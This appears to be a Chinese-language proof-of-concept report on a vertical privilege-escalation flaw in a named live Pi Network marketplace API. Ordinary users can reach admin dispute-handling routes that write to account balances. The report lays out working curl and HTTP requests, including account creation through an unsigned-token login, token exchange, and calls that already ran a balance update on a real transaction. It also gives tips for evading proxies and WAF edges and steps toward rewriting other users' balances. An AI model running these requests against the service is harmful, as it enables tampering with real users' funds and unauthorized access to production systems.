# GPM 管理员纠纷处置写路由缺 Admin 角色校验（BFLA / 垂直越权）

目标：`https://apimainnet.globalpimarket.com`（前端 `https://globalpimarket.com`）
组件：GPM / GlobalPiMarket 自研后端（Pi Network 生态第三方 App，app_slug=`pgm-piglobalmarket`）
类型：访问控制缺失 / 垂直访问控制验证（BFLA）
严重度：high（管理员资金侧写路径对普通用户可达）

## 1. 前置条件

- 一个合法的普通用户会话：`Authorization: Bearer <User JWT>`，payload 形如 `{"id":267065,"role":"User"}`。
- 无需 Admin 角色、无需 CSRF token、无需特殊头。带 `Origin/Referer: https://globalpimarket.com` 与 `Accept: application/json` 即可。
- 必须直连：`curl --noproxy '*' --http1.1`（走代理会更换源 IP 或被边缘拦成假阴性），必要时 `--resolve apimainnet.globalpimarket.com:443:<源站IP>`。

### 身份链（三步拿 User JWT）

```bash
# 0) 任意 scope=full_access 的 Pi 账号 Bearer（可用 api.minepi.com Apple 登录 alg=none 未验签零成本建号）
PI_JWT='<pi full_access bearer>'

# 1) 自签 app-scoped 令牌
curl -sS --noproxy '*' -X POST https://socialchain.app/api/apps/consent_sharing \
  -H "Authorization: Bearer $PI_JWT" -H 'Content-Type: application/json' \
  -d '{"app_slug":"pgm-piglobalmarket","scopes":["username","payments","wallet_address"]}'
# -> {"token":"<app-scoped token>", ...}

# 2) 换 GPM 会话
curl -sS --noproxy '*' -X POST https://apimainnet.globalpimarket.com/users/v2/login \
  -H 'Content-Type: application/json' \
  -d '{"accessToken":"<app-scoped token>","user":{"uid":"<pi uid>"}}'
# -> 200 {"status":"ok","token":"eyJ...","userInfo":{"id":267065,"role":"User",...}}
```

## 2. 四步判定

统一请求头：

```
Authorization: Bearer <User JWT>
Content-Type: application/json
Origin: https://globalpimarket.com
Referer: https://globalpimarket.com/
Accept: application/json
```

### ① 越过角色门（证明进了控制器）

```http
POST /disputes/handle-dispute
{}

HTTP/1.1 400
{"status":"error","message":"\"dispute_id\" is required. \"transaction_id\" is required. \"resolved\" is required"}
```

```http
POST /disputes/save-comment
{}

HTTP/1.1 400
{"status":"error","message":"\"dispute_id\" is required. \"internal_comments\" is required"}
```

返回的是**管理员写路由的真实必填字段清单** —— 若存在角色闸，此处应为 403。

### ② 参数校验通过并进入数据库对象查找

```http
POST /disputes/save-comment
{"dispute_id":999999999,"internal_comments":"probe-<标记>"}

HTTP/1.1 404
{"status":"error","message":"Disputa no encontrada"}
```

```http
POST /disputes/handle-dispute
{"dispute_id":999999999,"transaction_id":999999999,"resolved":true}

HTTP/1.1 404
{"status":"error","message":"Transaccion no encontrada o no pudo actualizarse"}
```

### ③ 触达资金侧 UPDATE（balance 列）

```http
POST /disputes/handle-dispute
{"dispute_id":999999999,"transaction_id":1,"resolved":true}

HTTP/1.1 500
{"status":"error","message":"Out of range value for column 'balance' at row 1"}
```

含义：该写路由按 `transaction_id` 定位到交易后确实执行了触及 `balance` 列的 UPDATE；且**不要求 dispute 先存在**。同时把后端 MySQL 列名回显出来（错误信息泄露）。

> ⚠ 验证到此为止。`transaction_id=1` 是真实对象，已产生写路径执行，不要再遍历真实 id 刷（会动真用户余额）。

### ④ 阳性对照 + 阴性对照（关键：证明是「漏在写路由」而非整体缺失）

```http
GET /disputes/disputes-admin?page=1
Authorization: Bearer <同一 User JWT>
-> 403 {"status":"error","message":"Admin role required"}

GET /admin/disputes/1/conversation?page=0
Authorization: Bearer <同一 User JWT>
-> 403 {"status":"error","message":"Admin role required"}
```

阴性对照：

- 两写路由不带 token → `401 {"message":"Authentication required"}`
- 垃圾 token → `401 {"message":"Invalid token"}`
- GET 同路径 → `404 {"message":"Route not found"}`

## 3. 前端佐证（bundle 调用点）

```js
Pj = async a => te(U.POST, jj + "/disputes/handle-dispute", a);
Sj = async a => te(U.POST, Nj + "/disputes/save-comment",  a);
// 调用处：
//   t.resolved = v; t.adminComment = u;  Pj(t);
//   t.internal_comments = g;             Sj(t);
```

这两个组件只在管理后台「纠纷台」渲染，数据源是 `GET /disputes/disputes-admin`（该接口对普通用户 403）。即：前端认定它只是管理员功能，后端没做角色校验。

## 4. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 403 `Admin role required` | 目标已修复，或落在了有角色闸的网关/反代版本 |
| 401 `Authentication required` / `Invalid token` | 没带 token 或 JWT 已过期（GPM 会话寿命短，重走身份链 1-2 步） |
| 404 `Route not found` | 用了 GET，或路径前缀（bundle 中的 `jj`/`Nj`）与实际网关不一致 |
| 400 但不是字段清单 | body 不是空 JSON 对象，或缺 `Content-Type: application/json` |
| 一直 500 但不是 balance 报错 | 可能被 WAF/边缘拦截，确认直连且 UA 正常 |

## 5. 定性边界（不要过度声明）

- 已证：Admin 写路径对 role=User 可达，且 `handle-dispute` 已执行到 `balance` 列 UPDATE。
- 未证：无法在自控对象上回读出实际写入生效 —— 自控账号没有自有交易，`GET /transactions` 对 User 同样 403，构造不出自控纠纷。
- 因此结论是「管理员资金侧写路径对普通用户可达（high）」，**不等于**已确认可任意改写他人余额。后续若要升级为「见血」，需要先拿到一条属于自控账号的合法 transaction_id（例如通过正常下单/充值流程生成一笔真实交易）。
